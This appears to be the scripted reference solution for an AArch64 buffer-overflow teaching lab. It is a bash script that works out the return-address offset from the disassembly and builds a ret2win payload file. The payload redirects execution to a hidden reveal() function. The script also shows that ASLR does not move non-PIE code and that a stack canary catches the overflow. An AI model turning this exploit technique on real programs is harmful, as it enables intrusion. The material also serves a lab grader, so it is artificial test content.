#!/bin/bash
# Scripted solution for the AArch64 buffer overflow lab (bufoverflow-arm64).
#
# ret2win (return-to-function / code reuse): the overflow runs past bof's frame
# and overwrites the return address (x30) that main restores before it returns.
# We overwrite it with the address of reveal(), a function present in the binary
# but never called in normal flow, which reads and prints the protected string.
# This places no code on the stack, so it needs no executable stack.  The program
# is built non-PIE, so reveal() has a fixed link-time address (from nm) that does
# not depend on ASLR; the exploit therefore makes no change to any host setting.
#
# Runs as the lab user in the grade container, driven by labrun.py.  Success
# prints EXPLOIT_SOLVED.
SECRET="My Ubuntu secret string is:"
cd "$HOME" || exit 2
echo "[*] arch: $(uname -m)  user: $(id -un)  ASLR=$(cat /proc/sys/kernel/randomize_va_space 2>/dev/null)"
./compile.sh >/dev/null 2>&1
[ -x ./stack ] || { echo "no stack binary"; echo EXPLOIT_FAILED; exit 2; }

# Frame facts: bof frame size F, buffer offset off; main's saved x30 sits
# F+8-off bytes past the start of buffer.  Parsed straight from the disassembly.
objdump -d stack > /tmp/stack.dis 2>/dev/null
eval "$(python3 -c '
import re
dis=open("/tmp/stack.dis").read().splitlines()
F=off=None; inbof=False
for ln in dis:
    m=re.search(r"^\s*([0-9a-f]+)\s+<bof>:", ln)
    if m: inbof=True; continue
    if not inbof: continue
    if re.match(r"[0-9a-f]+ <", ln.strip()): break
    m=re.search(r"stp\s+x29,\s*x30,\s*\[sp,\s*#-(0x[0-9a-f]+|\d+)\]!", ln)
    if m and F is None: F=int(m.group(1),0)
    m=re.search(r"sub\s+sp,\s*sp,\s*#(0x[0-9a-f]+|\d+)", ln)
    if m and F is None: F=int(m.group(1),0)
    m=re.search(r"add\s+x0,\s*sp,\s*#(0x[0-9a-f]+|\d+)", ln)
    if m and off is None: off=int(m.group(1),0)
if F is None or off is None: print("PARSE_FAIL=1")
else: print("F=%d; OFF=%d; OFFSET=%d" % (F,off,F+8-off))
')"
[ -z "$OFFSET" ] && { echo "frame parse failed"; echo EXPLOIT_FAILED; exit 2; }
echo "[*] bof frame F=$F  buffer off=$OFF  x30 offset=$OFFSET"

# reveal()'s address.  Non-PIE: the link-time symbol address is the runtime
# address, independent of ASLR.  (The manual also shows the gdb way: break, run,
# print reveal.)
RV=$(nm stack | awk '$3=="reveal"{print "0x"$1}')
[ -z "$RV" ] && { echo "nm gave no reveal address"; echo EXPLOIT_FAILED; exit 2; }
echo "[*] &reveal (from nm) = $RV"

# build the badfile: OFFSET filler bytes, then reveal's address over main's saved x30.
build() {
python3 - "$1" "$2" <<'PY'
import sys
addr=int(sys.argv[1],0); off=int(sys.argv[2])
buf=bytearray(b'A'*off)+addr.to_bytes(8,'little')
open('badfile','wb').write(buf)
PY
}

# --- Task 1: ret2win ---
build "$RV" "$OFFSET"
out=$(timeout 3 ./stack 2>/dev/null)
if echo "$out" | grep -qF "$SECRET"; then
  echo "[+] ret2win landed; reveal() printed the secret:"; echo "$out" | grep -F "$SECRET"
else
  echo "[-] ret2win did not land"
  echo "[=] &reveal=$RV  OFFSET=$OFFSET"
  echo "[=] out: $(echo "$out" | tr '\n' '|' | tail -c 140)"
  echo EXPLOIT_FAILED; exit 1
fi

# --- Task 2 (observation, no host change): ASLR does not relocate non-PIE code ---
echo "[*] Task 2: ASLR=$(cat /proc/sys/kernel/randomize_va_space 2>/dev/null); non-PIE reveal address is stable:"
a=$(nm stack | awk '$3=="reveal"{print $1}'); timeout 3 ./stack >/dev/null 2>&1; b=$(nm stack | awk '$3=="reveal"{print $1}')
[ "$a" = "$b" ] && echo "[*] reveal stays at 0x$a across runs (a PIE build would move; see the manual)" || echo "[*] reveal moved"

# --- Task 3: the stack protector detects the overflow ---
echo "[*] Task 3: recompile with -fstack-protector-all ..."
gcc -g -o stack_sp -fstack-protector-all -no-pie stack.c 2>/dev/null
sp=$(timeout 2 ./stack_sp 2>&1)   # reads the same overflow badfile
echo "$sp" | grep -q 'stack smashing detected' \
  && echo "[*] stack-protector: canary fired (*** stack smashing detected ***)" \
  || echo "[*] stack-protector: no canary line (output: $(echo "$sp" | tr '\n' ' ' | tail -c 80))"
rm -f stack_sp

# leave the Task-1 badfile in place
build "$RV" "$OFFSET"
echo "EXPLOIT_SOLVED"
exit 0
